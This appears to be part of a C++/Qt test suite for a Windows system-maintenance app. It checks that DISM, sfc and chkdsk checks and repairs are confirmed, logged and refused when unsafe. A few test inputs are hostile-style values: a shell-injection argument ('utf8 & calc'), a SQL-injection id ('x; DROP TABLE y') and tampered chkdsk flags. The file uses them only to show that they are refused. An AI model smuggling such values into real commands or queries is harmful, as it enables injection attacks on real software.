        const auto runToEnd = [&](const QString& id, const QString& drive, const QStringList& args) {
            plan[id] = args;
            const auto started = health.run(id, drive);
            check(started.value("ok").toBool(), "Check starts: " + id + " " + started.value("message").toString());
            check(waitUntil([&] { return !health.workerRunningForTest(); }, 30000), "Check ends: " + id);
            return health.lastResult();
        };
        const auto rowCount = [&] { Db db(dbFile); return db.scalar("SELECT count(*) FROM maintenance_runs").toInt(); };
        const auto readLog = [&](const QString& path) { QFile file(path); return file.open(QIODevice::ReadOnly) ? QString::fromUtf8(file.readAll()) : QString(); };

        // Refusals: nothing is launched and nothing is recorded.
        health.setElevatedForTest(false);
        check(!health.canRun() && !health.blockedReason().isEmpty() && !health.run("sfc_verify_only").value("ok").toBool(), "Limited mode refuses to run a check");
        health.setElevatedForTest(true);
        check(health.canRun(), "Administrator mode can run checks");
        const QList<QStringList> refused{{"dism_restore_health", ""}, {"sfc_scannow", ""}, {"chkdsk_fix", "C"}, {"cmd", ""}, {"", ""},
                                {"sfc_verify_only", "C"}, {"dism_check_health", "C:"}, {"chkdsk_read_only", ""}, {"chkdsk_read_only", "C:"},
                                {"chkdsk_read_only", "C /f"}, {"chkdsk_read_only", "CD"}, {"chkdsk_read_only", "\\\\server\\share"}, {"chkdsk_read_only", "Z"}};
        for (const auto& bad : refused) {
            check(!health.run(bad[0], bad[1]).value("ok").toBool(), "Refused: [" + bad.join("|") + "]");
        }
        check(launches == 0 && rowCount() == 0, "Refused requests launch nothing and record nothing");
        busyTools = {"dism.exe"};
        const auto busy = health.run("dism_check_health");
        check(!busy.value("ok").toBool() && busy.value("message").toString().contains("dism.exe") && launches == 0, "An already running DISM is reported, not started over");
        busyTools.clear();

        // DISM style output (UTF-8 / OEM), exit code 0.
        auto result = runToEnd("dism_check_health", "", {"utf8", "0"});
        check(result.value("outcome") == "no_problems_reported" && result.value("text").toString().contains("no component store corruption"), "DISM clean result worded as the tool said");
        check(health.logLines().contains("No component store corruption detected.") && health.logLines().size() == 3, "Live lines were streamed and blank lines dropped");
        check(notices == 1 && !lastNotice.contains(base) && !lastNotice.contains("logs"), "One finished notice, without a path");
        check(rowCount() == 1, "The run is recorded");
        { Db db(dbFile);
          check(db.scalar("SELECT state FROM maintenance_runs").toString() == "finished" && db.scalar("SELECT exit_code FROM maintenance_runs").toInt() == 0 &&
                db.scalar("SELECT command_id FROM maintenance_runs").toString() == "dism_check_health" && db.scalar("SELECT drive IS NULL FROM maintenance_runs").toInt() == 1 &&
                db.scalar("SELECT outcome_kind FROM maintenance_runs").toString() == "no_problems_reported" && !db.scalar("SELECT finished_utc FROM maintenance_runs").toString().isEmpty(), "Run row: command, exit code, state, outcome"); }
        const auto logPath = health.currentLogPath();
        const auto logText = readLog(logPath);
        check(logText.contains("Command: dism.exe /Online /Cleanup-Image /CheckHealth") && logText.contains("No component store corruption detected.") &&
              logText.contains("Exit code: 0") && logText.contains("Administrator: yes"), "App-owned log file holds the command, output and exit code");
        check(logPath.startsWith(base + "/logs/") && QFileInfo(logPath).size() > 0, "The log lives in the app's log folder");
        check(!health.revealLog(base + "/not-a-log.txt") && !health.revealLog(base + "/logs/../maintenance.sqlite"), "Only files in the log folder can be revealed");

        // sfc writes UTF-16: with a byte-order mark, and without one.
        result = runToEnd("sfc_verify_only", "", {"utf16bom", "0"});
        check(health.logLines().contains("Beginning system scan.  This process will take some time.") && result.value("outcome") == "no_problems_reported", "UTF-16 output with a BOM is decoded");
        result = runToEnd("sfc_verify_only", "", {"utf16", "0"});
        check(health.logLines().contains("Details are included in the CBS.Log") && result.value("outcome") == "problems_reported" &&
              result.value("text").toString().contains("Nothing was repaired"), "UTF-16 output without a BOM is decoded; problems reported as the tool stated");
        result = runToEnd("sfc_verify_only", "", {"utf16progress", "0"});
        check(health.progress() == 100 && !health.logLines().join("\n").contains("% complete"), "sfc progress is parsed and kept out of the log view");
        check(readLog(health.currentLogPath()).contains("Verification 100% complete."), "Progress milestones are kept in the log file");
        // DISM progress bars redraw with bare CR.
        result = runToEnd("dism_scan_health", "", {"progress", "0"});
        check(health.progress() == 100 && health.logLines().size() == 2 && !health.logLines().join("\n").contains("====="), "DISM progress bar parsed; no bar lines in the view");
        // OEM code page bytes (0x82 is e-acute in the common OEM pages).
        result = runToEnd("chkdsk_read_only", "c", {"oem", "0"});
        check(health.logLines().first().startsWith("Caf") && !health.logLines().first().contains(QChar(0xFFFD)) && health.logLines().first().size() > 4 && result.value("outcome") == "no_problems_reported", "OEM output is decoded and chkdsk exit 0 is read as documented");
        { Db db(dbFile); check(db.scalar("SELECT drive FROM maintenance_runs WHERE command_id='chkdsk_read_only'").toString() == "C", "chkdsk drive stored as an upper-case letter"); }
        check(readLog(health.currentLogPath()).contains("Command: chkdsk.exe C:") && !readLog(health.currentLogPath()).contains("chkdsk.exe C: /"), "chkdsk runs with the drive only");
        // Exit codes are reported as the tool documents them.
        result = runToEnd("chkdsk_read_only", "D", {"blank", "3"});
        check(result.value("outcome") == "failed" && result.value("text").toString().contains("exit code 3"), "chkdsk 3 without a message is not called clean");
        result = runToEnd("dism_scan_health", "", {"utf8", "740"});
        check(result.value("outcome") == "failed" && result.value("text").toString().contains("740") && notices == 8, "A non-zero DISM exit code is a failure");
        { Db db(dbFile); check(db.scalar("SELECT state FROM maintenance_runs ORDER BY started_utc DESC, rowid DESC LIMIT 1").toString() == "failed" &&
                               db.scalar("SELECT exit_code FROM maintenance_runs ORDER BY rowid DESC LIMIT 1").toInt() == 740, "Failed run recorded with its exit code"); }

        // Bounded live view; the file keeps everything.
        runToEnd("dism_check_health", "", {"flood", "0"});
        check(health.logLines().size() == 2000 && health.droppedLines() == 3000 && health.logLines().last() == "line 4999", "The live view is bounded and says how many lines were dropped");
        check(readLog(health.currentLogPath()).contains("line 0\n") && readLog(health.currentLogPath()).contains("line 4999\n"), "The log file keeps every line");

        // Cancel: a hanging tool is stopped; no result and no finished notice.
        plan["sfc_verify_only"] = {"hang", "0"};
        const int noticesBefore = notices;
        check(health.run("sfc_verify_only").value("ok").toBool() && health.running(), "A long check starts");
        check(!health.run("dism_check_health").value("ok").toBool() && !health.run("sfc_verify_only").value("ok").toBool(), "Only one check runs at a time");
        check(waitUntil([&] { return health.logLines().contains("Started and waiting"); }, 15000), "Output arrives while the check runs");
        health.cancel();
        check(waitUntil([&] { return !health.workerRunningForTest(); }, 30000), "A cancelled check ends");
        check(health.lastResult().value("outcome") == "cancelled" && health.lastResult().value("text").toString().contains("no result") && notices == noticesBefore, "Cancel gives no result and no finished notice");
        { Db db(dbFile); check(db.scalar("SELECT state FROM maintenance_runs ORDER BY rowid DESC LIMIT 1").toString() == "cancelled", "Cancelled run recorded as cancelled"); }
        check(readLog(health.currentLogPath()).contains("Started and waiting"), "A cancelled run keeps its partial log");

        // A tool that cannot start is reported as not started, never as clean.
        health.setLaunchResolver([&](const zeroday::maintenance::ResolvedCommand&, QString*) -> std::optional<zeroday::LaunchSpec> {
            return zeroday::LaunchSpec{QDir::toNativeSeparators(base + "/missing-tool.exe"), {}};
        });
        check(health.run("dism_check_health").value("ok").toBool(), "A missing program is attempted");
        check(waitUntil([&] { return !health.workerRunningForTest(); }, 15000) && health.lastResult().value("outcome") == "not_started", "A tool that cannot start is reported as not started");
        health.setLaunchResolver([&](const zeroday::maintenance::ResolvedCommand&, QString* problem) -> std::optional<zeroday::LaunchSpec> {
            if (problem) *problem = "Tool missing";
            return std::nullopt;
        });
        const int rowsBeforeMissing = rowCount();
        check(!health.run("dism_check_health").value("ok").toBool() && rowCount() == rowsBeforeMissing, "A tool that cannot be located is refused and not recorded");

        // History and restart recovery.
        health.reloadHistory();
        check(health.history().size() == rowCount() && health.history().first().toMap().value("title").toString().contains("Component store"), "History lists runs, newest first");
        {   Db db(dbFile);
            db.exec("INSERT INTO maintenance_runs(id,command_id,started_utc,state) VALUES('stuck','sfc_verify_only','2026-11-10T00:00:00Z','running')"); }
        check(zeroday::initialize_database(dbFile).ready, "Reopening the database");
        { Db db(dbFile);
          check(db.scalar("SELECT state FROM maintenance_runs WHERE id='stuck'").toString() == "interrupted" && !db.scalar("SELECT finished_utc FROM maintenance_runs WHERE id='stuck'").toString().isEmpty(), "A run left open by a closed app is marked interrupted");
          QSqlQuery q(db.db);
          check(!q.exec("INSERT INTO maintenance_runs(id,command_id,drive,started_utc,state) VALUES('bad','chkdsk_read_only','C:','2026-11-10','running')"), "The schema refuses a drive that is not one letter");
          check(!q.exec("INSERT INTO maintenance_runs(id,command_id,started_utc,state) VALUES('bad2','x; DROP TABLE y','2026-11-10','running')"), "The schema refuses odd command ids");
          check(!q.exec("INSERT INTO maintenance_runs(id,command_id,started_utc,state) VALUES('bad3','sfc_verify_only','2026-11-10','done')"), "The schema refuses unknown states"); }

        // Production resolver: absolute System32 file, fixed arguments; nothing is run here.
        {
            const QList<QStringList> production{{"dism_check_health", "", "dism.exe"}, {"dism_scan_health", "", "dism.exe"}, {"sfc_verify_only", "", "sfc.exe"}, {"chkdsk_read_only", "C", "chkdsk.exe"}};
            for (const auto& entry : production) {
                const auto resolved = zeroday::maintenance::resolve_command(entry[0].toStdString(), entry[1].toStdString());
                QString problem;
                const auto spec = zeroday::systemLaunchSpec(*resolved.command, &problem);
#ifdef Q_OS_WIN
                const auto system = QDir::fromNativeSeparators(qEnvironmentVariable("SystemRoot")) + "/System32/" + entry[2];
                check(spec && QDir::fromNativeSeparators(spec->executable).compare(system, Qt::CaseInsensitive) == 0 && QFileInfo(spec->executable).isAbsolute(), "Production launch uses the absolute System32 path: " + entry[0] + " " + problem);
                check(spec && spec->arguments == (entry[0] == "dism_check_health" ? QStringList{"/Online", "/Cleanup-Image", "/CheckHealth"} : entry[0] == "dism_scan_health" ? QStringList{"/Online", "/Cleanup-Image", "/ScanHealth"} : entry[0] == "sfc_verify_only" ? QStringList{"/verifyonly"} : QStringList{"C:"}), "Production arguments are the fixed vector: " + entry[0]);
#else
                check(!spec, "Not available off Windows");
#endif
            }
            auto tampered = *zeroday::maintenance::resolve_command("chkdsk_read_only", "C").command;
            tampered.arguments = {"C:", "/f"};
            QString why;
            check(!zeroday::systemLaunchSpec(tampered, &why) && !why.isEmpty(), "A tampered command (chkdsk /f) is never turned into a launch");
            auto restore = *zeroday::maintenance::resolve_command("dism_check_health", "").command;
            restore.arguments = {"/Online", "/Cleanup-Image", "/RestoreHealth"};
            check(!zeroday::systemLaunchSpec(restore, &why), "DISM /RestoreHealth is never turned into a launch");
            zeroday::LaunchSpec relative{"dism.exe", {}};
            std::atomic<bool> noCancel{false};
            check(!zeroday::runProcess(relative, noCancel, {}).started, "A non-absolute program path is refused by the runner");
            zeroday::LaunchSpec injected{QDir::toNativeSeparators(helper), {"utf8 & calc"}};
            check(!zeroday::runProcess(injected, noCancel, {}).started, "An argument with a space or shell text is refused by the runner");
            check(zeroday::fixedLocalDrives().isEmpty() || zeroday::isFixedLocalDrive(zeroday::fixedLocalDrives().first()), "Fixed drive listing is consistent");
            check(!zeroday::isFixedLocalDrive("C:") && !zeroday::isFixedLocalDrive("") && !zeroday::isFixedLocalDrive("CC"), "Only a single letter names a drive");
        }
        zeroday::MaintenanceController offline(false, {}, true);
        check(!offline.canRun() && !offline.run("sfc_verify_only").value("ok").toBool(), "No health checks without storage");
        QDir(base).removeRecursively();
    }
    {   // System repairs and wizard (M23): fake launches only; the real DISM, sfc and chkdsk repairs are never run.
        const auto base = root + "/repairs";
        QDir().mkpath(base);
        const auto dbFile = base + "/repairs.sqlite";
        check(zeroday::initialize_database(dbFile).ready, "Repairs fixture database");
        const QString helper = QDir::toNativeSeparators(QDir::fromNativeSeparators(QStringLiteral(ZERODAY_MAINTENANCE_HELPER)));
        const auto waitUntil = [](const std::function<bool()>& done, int ms) {
            QElapsedTimer clock; clock.start();
            while (!done() && clock.elapsed() < ms) { QCoreApplication::processEvents(); QThread::msleep(5); }
            return done();
        };
        QHash<QString, QStringList> plan;
        int launches = 0;
        QStringList launchedArgs;
        zeroday::MaintenanceController health(true, dbFile, true);
        health.setLogDirectoryForTest(base + "/logs");
        health.setLaunchResolver([&](const zeroday::maintenance::ResolvedCommand& command, QString*) -> std::optional<zeroday::LaunchSpec> {
            ++launches;
            launchedArgs.clear();
            for (const auto& a : command.arguments) launchedArgs << QString::fromStdString(a);
            return zeroday::LaunchSpec{helper, plan.value(QString::fromStdString(command.key))};
        });
        health.setDriveProbe([](const QString& letter) { return letter == "C" || letter == "D"; });
        health.setRunningProbe([] { return QStringList{}; });
        health.setSystemDriveProbe([] { return QStringLiteral("C"); });
        QString sourceVerdict;
        health.setSourceProbe([&](const QString&, const QString&) { return sourceVerdict; });
        const auto rowCount = [&] { Db db(dbFile); return db.scalar("SELECT count(*) FROM maintenance_runs").toInt(); };
        const auto readLog = [&](const QString& path) { QFile file(path); return file.open(QIODevice::ReadOnly) ? QString::fromUtf8(file.readAll()) : QString(); };
        const auto request = [](const QString& id, const QString& drive = {}) { return QVariantMap{{"command", id}, {"drive", drive}, {"sourceKind", "none"}}; };
        const auto confirmed = [&](QVariantMap r) {
            const auto d = health.describeRepair(r);
            r["confirmedCommand"] = d.value("command");
            r["windowsUpdateAcknowledged"] = d.value("needsUpdateAck");
            r["restartAcknowledged"] = d.value("needsRestartAck");
            return r;
        };
        const auto repairToEnd = [&](const QVariantMap& r, const QStringList& args) {
            plan[r.value("command").toString()] = args;
            const auto started = health.runRepair(r);
            check(started.value("ok").toBool(), "Repair starts: " + r.value("command").toString() + " " + started.value("message").toString());
            check(waitUntil([&] { return !health.workerRunningForTest(); }, 30000), "Repair ends: " + r.value("command").toString());
            return health.lastResult();
        };

        // Refusals: nothing is launched and nothing is recorded.
        health.setElevatedForTest(false);
        check(!health.runRepair(confirmed(request("sfc_scan_now"))).value("ok").toBool(), "Limited mode refuses repairs");
        health.setElevatedForTest(true);
        check(!health.run("sfc_scan_now").value("ok").toBool() && !health.run("chkdsk_fix", "C").value("ok").toBool() &&
              !health.run("dism_restore_health").value("ok").toBool(), "The read-only entry point never starts a repair");
        check(!health.runRepair(request("sfc_scan_now")).value("ok").toBool(), "A repair without confirmation is refused");
        auto wrong = confirmed(request("chkdsk_fix", "C"));
        wrong["confirmedCommand"] = "chkdsk.exe C: /r";
        check(!health.runRepair(wrong).value("ok").toBool(), "A confirmation for another command is refused");
        auto noRestart = confirmed(request("chkdsk_fix_bad_sectors", "D"));
        noRestart["restartAcknowledged"] = false;
        check(!health.runRepair(noRestart).value("ok").toBool(), "chkdsk without the restart acknowledgement is refused");
        auto noUpdate = confirmed(request("dism_restore_health"));
        noUpdate["windowsUpdateAcknowledged"] = false;
        check(!health.runRepair(noUpdate).value("ok").toBool(), "RestoreHealth without the Windows Update acknowledgement is refused");
        const QList<QVariantMap> badRequests{request("sfc_verify_only"), request("chkdsk_read_only", "C"), request("cmd"), request(""),
                                             request("chkdsk_fix", "Z"), request("chkdsk_fix", "C:"), request("chkdsk_fix", "C /x"), request("sfc_scan_now", "C"),
                                             QVariantMap{{"command", "dism_restore_health"}, {"sourceKind", "http"}},
                                             QVariantMap{{"command", "dism_restore_health"}, {"sourceKind", "wim"}, {"sourcePath", "D:\\my images\\install.wim"}, {"sourceIndex", 1}},
                                             QVariantMap{{"command", "dism_restore_health"}, {"sourceKind", "wim"}, {"sourcePath", "\\\\server\\share\\install.wim"}, {"sourceIndex", 1}},
                                             QVariantMap{{"command", "sfc_scan_now"}, {"sourceKind", "wim"}, {"sourcePath", "D:\\install.wim"}, {"sourceIndex", 1}}};
        for (const auto& bad : badRequests) {
            check(!health.describeRepair(bad).value("ok").toBool(), "Not describable: " + bad.value("command").toString() + " " + bad.value("drive").toString() + " " + bad.value("sourcePath").toString());
            auto forced = bad;
            forced["confirmedCommand"] = "x";
            forced["windowsUpdateAcknowledged"] = true;
            forced["restartAcknowledged"] = true;
            check(!health.runRepair(forced).value("ok").toBool(), "Refused repair: " + bad.value("command").toString());
        }
        sourceVerdict = "The install image file does not exist.";
        const QVariantMap missingSource{{"command", "dism_restore_health"}, {"sourceKind", "wim"}, {"sourcePath", "D:\\sources\\install.wim"}, {"sourceIndex", 1}};
        check(!health.describeRepair(missingSource).value("ok").toBool() && health.describeRepair(missingSource).value("message").toString().contains("does not exist"),
              "A source the platform cannot find is refused");
        sourceVerdict.clear();
        check(launches == 0 && rowCount() == 0, "Refused repairs launch nothing and record nothing");

        // The confirmation dialog's facts come from the core disclosure.
        const auto restoreInfo = health.describeRepair(request("dism_restore_health"));
        check(restoreInfo.value("ok").toBool() && restoreInfo.value("command") == "dism.exe /Online /Cleanup-Image /RestoreHealth" &&
              restoreInfo.value("needsUpdateAck").toBool() && restoreInfo.value("network").toString().contains("Windows Update") &&
              !restoreInfo.value("duration").toString().isEmpty() && restoreInfo.value("stopping").toString().contains("Cannot be safely stopped"), "RestoreHealth description");
        const auto sysInfo = health.describeRepair(request("chkdsk_fix", "c"));
        check(sysInfo.value("systemVolume").toBool() && sysInfo.value("schedulesAtRestart").toBool() && sysInfo.value("restart").toString().contains("chkntfs /x C:") &&
              sysInfo.value("command") == "chkdsk.exe C: /f", "chkdsk on the Windows drive is described as scheduled for restart");
        const auto dataInfo = health.describeRepair(request("chkdsk_fix_bad_sectors", "D"));
        check(!dataInfo.value("systemVolume").toBool() && dataInfo.value("maySchedule").toBool() && dataInfo.value("answers").toString().contains("N (no)"), "chkdsk /r on another drive");
        check(health.repairs().size() == 4 && health.commands().size() == 4, "Four repairs listed separately from the four checks");

        // RestoreHealth with Windows Update (acknowledged), recorded with a repair outcome.
        auto result = repairToEnd(confirmed(request("dism_restore_health")), {"restore", "0"});
        check(result.value("outcome") == "repairs_reported" && result.value("outcomeLabel") == "Repairs reported" &&
              result.value("text").toString().contains("corruption was repaired"), "RestoreHealth result worded as DISM stated it");
        { Db db(dbFile); check(db.scalar("SELECT outcome_kind FROM maintenance_runs WHERE command_id='dism_restore_health'").toString() == "repairs_reported" &&
                               db.scalar("SELECT state FROM maintenance_runs WHERE command_id='dism_restore_health'").toString() == "finished", "Repair outcome stored (schema 11)"); }
        auto logText = readLog(health.currentLogPath());
        check(logText.contains("system repair (changes Windows)") && logText.contains("Command: dism.exe /Online /Cleanup-Image /RestoreHealth") &&
              logText.contains("Windows Update contact: yes, acknowledged") && logText.contains("Exit code: 0"), "Repair log names the command and the acknowledgement");
        check(health.lastInputForTest().empty(), "DISM gets no stdin answers");

        // RestoreHealth from a validated local image: /Source and /LimitAccess, no Windows Update acknowledgement needed.
        QVariantMap local{{"command", "dism_restore_health"}, {"sourceKind", "wim"}, {"sourcePath", "d:/sources/install.wim"}, {"sourceIndex", 3}};
        const auto localInfo = health.describeRepair(local);
        check(localInfo.value("ok").toBool() && !localInfo.value("needsUpdateAck").toBool() &&
              localInfo.value("command") == "dism.exe /Online /Cleanup-Image /RestoreHealth /Source:WIM:D:\\sources\\install.wim:3 /LimitAccess", "Local source command");
        result = repairToEnd(confirmed(local), {"restore", "0"});
        check(launchedArgs.contains("/LimitAccess") && launchedArgs.contains("/Source:WIM:D:\\sources\\install.wim:3"), "The launched vector has the source and /LimitAccess");

        // sfc /scannow cannot be stopped; the stop request is refused and the run finishes.
        plan["sfc_scan_now"] = {"sleep", "0"};
        check(health.runRepair(confirmed(request("sfc_scan_now"))).value("ok").toBool(), "sfc /scannow starts");
        check(health.running() && health.repairRunning() && !health.canStop() && health.stopNote().contains("Cannot be safely stopped"), "A running repair offers no Stop");
        check(!health.runRepair(confirmed(request("sfc_scan_now"))).value("ok").toBool() && !health.run("dism_check_health").value("ok").toBool(), "One tool at a time");
        health.cancel();
        check(health.status().contains("Cannot be safely stopped"), "Stop is refused with the reason");
        check(waitUntil([&] { return !health.workerRunningForTest(); }, 30000) && health.lastResult().value("outcome") == "no_problems_reported", "The repair ran to the end");
        result = repairToEnd(confirmed(request("sfc_scan_now")), {"scannow", "0"});
        check(result.value("outcome") == "repairs_reported" && health.progress() == 100, "sfc repaired, UTF-16 output read");

        // chkdsk on the Windows drive: answers Y to scheduling; never a forced dismount.
        result = repairToEnd(confirmed(request("chkdsk_fix", "C")), {"chkdsk_prompts", "0"});
        check(health.lastInputForTest() == "Y\r\n" && health.logLines().contains("Answer 1: Y") && result.value("outcome") == "scheduled_at_restart" &&
              result.value("text").toString().contains("chkntfs /x"), "Windows drive: the check is scheduled for restart, as chkdsk said");
        check(readLog(health.currentLogPath()).contains("Answers given to the tool's questions"), "The answers are logged");
        // chkdsk on another drive: N to dismount, then Y to scheduling.
        result = repairToEnd(confirmed(request("chkdsk_fix_bad_sectors", "D")), {"chkdsk_prompts", "0"});
        check(health.lastInputForTest() == "N\r\nY\r\n" && health.logLines().contains("Answer 1: N") && health.logLines().contains("Answer 2: Y") &&
              result.value("outcome") == "scheduled_at_restart", "Other drive: no forced dismount, then scheduled");
        check(readLog(health.currentLogPath()).contains("Command: chkdsk.exe D: /r"), "chkdsk /r command logged");

        // chkdsk can be stopped before it starts working...
        plan["chkdsk_fix"] = {"hang", "0"};
        check(health.runRepair(confirmed(request("chkdsk_fix", "D"))).value("ok").toBool() && health.canStop(), "chkdsk can be stopped before it works");
        check(waitUntil([&] { return health.logLines().contains("Started and waiting"); }, 15000), "chkdsk output arrives");
        health.cancel();
        check(waitUntil([&] { return !health.workerRunningForTest(); }, 30000) && health.lastResult().value("outcome") == "cancelled" &&
              health.lastResult().value("text").toString().contains("nothing was repaired"), "Stopped chkdsk: nothing repaired, no result");
        // ...but not once it prints a percentage.
        plan["chkdsk_fix"] = {"chkdsk_work", "0"};
        check(health.runRepair(confirmed(request("chkdsk_fix", "D"))).value("ok").toBool(), "Working chkdsk starts");
        check(waitUntil([&] { return !health.canStop(); }, 15000) && health.running() && health.stopNote().contains("started checking"), "After its first percentage chkdsk has no Stop");
        health.cancel();
        check(health.status().contains("cannot be safely stopped"), "Stop is refused once chkdsk works");
        check(waitUntil([&] { return !health.workerRunningForTest(); }, 30000) && health.lastResult().value("outcome") == "no_problems_reported", "A refused stop lets chkdsk finish");

        // The guided wizard: every step is an explicit call; results move it on.
        const int launchesBefore = launches;
        health.wizardStart();
        auto w = health.wizard();
        check(w.value("active").toBool() && w.value("current") == "check_health" && !health.running() && launches == launchesBefore, "Starting the wizard runs nothing");
        check(!health.runRepair(confirmed(QVariantMap{{"command", "sfc_scan_now"}, {"sourceKind", "none"}, {"wizard", true}})).value("ok").toBool(), "A repair that is not the current step is refused");
        plan["dism_check_health"] = {"utf8", "0"};
        check(health.wizardRunCheck().value("ok").toBool() && waitUntil([&] { return !health.workerRunningForTest(); }, 30000), "Wizard step 1 runs on click");
        w = health.wizard();
        check(w.value("current") == "scan_health" && w.value("currentState") == "ready" && !health.running(), "The next step waits for a click");
        plan["dism_scan_health"] = {"repairable", "0"};
        health.wizardRunCheck();
        waitUntil([&] { return !health.workerRunningForTest(); }, 30000);
        w = health.wizard();
        check(w.value("current") == "restore_health" && w.value("currentIsRepair").toBool() && !health.wizardRunCheck().value("ok").toBool(),
              "Corruption reported: RestoreHealth is next and needs the repair confirmation");
        auto step = confirmed(request("dism_restore_health"));
        step["wizard"] = true;
        repairToEnd(step, {"restore", "0"});
        w = health.wizard();
        check(w.value("current") == "sfc_scan_now" && health.wizardSkip() && health.wizard().value("current") == "recheck", "Repair recorded; sfc skipped explicitly");
        plan["sfc_verify_only"] = {"utf16bom", "0"};
        health.wizardRunCheck();
        waitUntil([&] { return !health.workerRunningForTest(); }, 30000);
        w = health.wizard();
        check(w.value("finished").toBool() && w.value("restartSuggested").toBool() && w.value("summary").toStringList().size() == 6 &&
              w.value("summary").toStringList().at(3).contains("skipped"), "Summary with the skipped step and a restart suggestion");
        health.wizardClose();
        check(!health.wizard().value("active").toBool(), "The wizard closes");

        // Production resolver for repairs: absolute System32 path, fixed vector; nothing is run here.
        {
            const QList<QStringList> production{{"dism_restore_health", "", "dism.exe"}, {"sfc_scan_now", "", "sfc.exe"}, {"chkdsk_fix", "C", "chkdsk.exe"}, {"chkdsk_fix_bad_sectors", "C", "chkdsk.exe"}};
            for (const auto& entry : production) {
                const auto resolved = zeroday::maintenance::resolve_repair(entry[0].toStdString(), entry[1].toStdString());
                QString problem;
                const auto spec = zeroday::systemLaunchSpec(*resolved.command, &problem);
#ifdef Q_OS_WIN
                const auto system = QDir::fromNativeSeparators(qEnvironmentVariable("SystemRoot")) + "/System32/" + entry[2];
                check(spec && QDir::fromNativeSeparators(spec->executable).compare(system, Qt::CaseInsensitive) == 0, "Repair launch uses the System32 path: " + entry[0] + " " + problem);
#else
                check(!spec, "Not available off Windows");
#endif
            }
            auto tampered = *zeroday::maintenance::resolve_repair("chkdsk_fix", "C").command;
            tampered.arguments.push_back("/x");
            QString why;
            check(!zeroday::systemLaunchSpec(tampered, &why), "A tampered repair (chkdsk /f /x) is never turned into a launch");
            auto spaced = *zeroday::maintenance::resolve_repair("dism_restore_health", "").command;
            spaced.arguments.push_back("/Source:WIM:C:\\a b\\x.wim:1");
            check(!zeroday::systemLaunchSpec(spaced, &why), "An unvalidated /Source is never turned into a launch");
            // A non-killable run ignores a stop request it is not allowed to honour.
            std::atomic<bool> stopNow{true};
            zeroday::RunOptions options;
            options.killable = false;
            options.may_stop = [] { return false; };
            const auto kept = zeroday::runProcess(zeroday::LaunchSpec{helper, {"sleep", "0"}}, stopNow, {}, options);
            check(kept.started && !kept.cancelled && kept.stop_refused && kept.exit_code == 0, "The runner never kills a repair it may not stop");
#ifdef Q_OS_WIN
            check(zeroday::systemDriveLetter().size() == 1, "The Windows drive letter is known");
#endif
        }

        // Closing the app during a repair leaves the tool running and the row open (marked interrupted at the next start).
        {
            QElapsedTimer clock;
            QString openLog;
            {
                zeroday::MaintenanceController closing(true, dbFile, true);
                closing.setLogDirectoryForTest(base + "/logs");
                closing.setLaunchResolver([&](const zeroday::maintenance::ResolvedCommand&, QString*) -> std::optional<zeroday::LaunchSpec> {
                    return zeroday::LaunchSpec{helper, {"sleep", "0"}};
                });
                closing.setRunningProbe([] { return QStringList{}; });
                auto r = request("sfc_scan_now");
                r["confirmedCommand"] = "sfc.exe /scannow";
                check(closing.runRepair(r).value("ok").toBool() && closing.repairRunning(), "A repair runs in a controller about to close");
                openLog = closing.currentLogPath();
                waitUntil([&] { return closing.logLines().contains("Repair in progress"); }, 15000);
                clock.start();
            }
            check(clock.elapsed() < 1400, "Closing does not wait for or kill the repair");
            check(readLog(openLog).contains("closed") && readLog(openLog).contains("was not stopped"), "The log says the app closed while the repair kept running");
            { Db db(dbFile); check(db.scalar("SELECT count(*) FROM maintenance_runs WHERE state='running'").toInt() == 1, "The unfinished repair row is left open"); }
            QThread::msleep(1600);  // let the helper finish before the fixture folder is removed
            check(zeroday::initialize_database(dbFile).ready, "Reopening after the close");
            { Db db(dbFile); check(db.scalar("SELECT count(*) FROM maintenance_runs WHERE state='interrupted'").toInt() == 1, "It is marked interrupted at the next start"); }
        }
        { Db db(dbFile);
          QSqlQuery q(db.db);
          check(q.exec("INSERT INTO maintenance_runs(id,command_id,started_utc,state,outcome_kind) VALUES('ok','chkdsk_fix','2026-11-10','finished','scheduled_at_restart')"), "The schema accepts repair outcomes");
          check(!q.exec("INSERT INTO maintenance_runs(id,command_id,started_utc,state,outcome_kind) VALUES('bad','sfc_scan_now','2026-11-10','finished','fixed')"), "The schema still refuses 'fixed'"); }
        QDir(base).removeRecursively();
    }
    {
        using zeroday::BackupController;
        check(BackupController::targetProblem("C:", "C").contains("different"), "Image backup refuses the Windows system drive");
        check(BackupController::targetProblem("not-a-drive", "C").contains("mounted"), "Image backup refuses free-text destinations");
        check(BackupController::targetProblem("E:\\", "C").isEmpty(), "Image backup accepts a separate drive-letter target");
        check(BackupController::commandText("E:\\") == "wbadmin.exe start backup -backupTarget:E: -allCritical -vssCopy -quiet",
              "Image backup command is a fixed allow-listed vector shown for confirmation");
        BackupController limited(false);
        const auto refused = limited.start("E:", BackupController::commandText("E:"));
        check(!refused.value("ok").toBool(), "Limited mode never launches Windows image backup");
    }
    std::cout << checks << " backend fixture assertions; " << failures << " failures.\n";
    return failures ? 1 : 0;
}
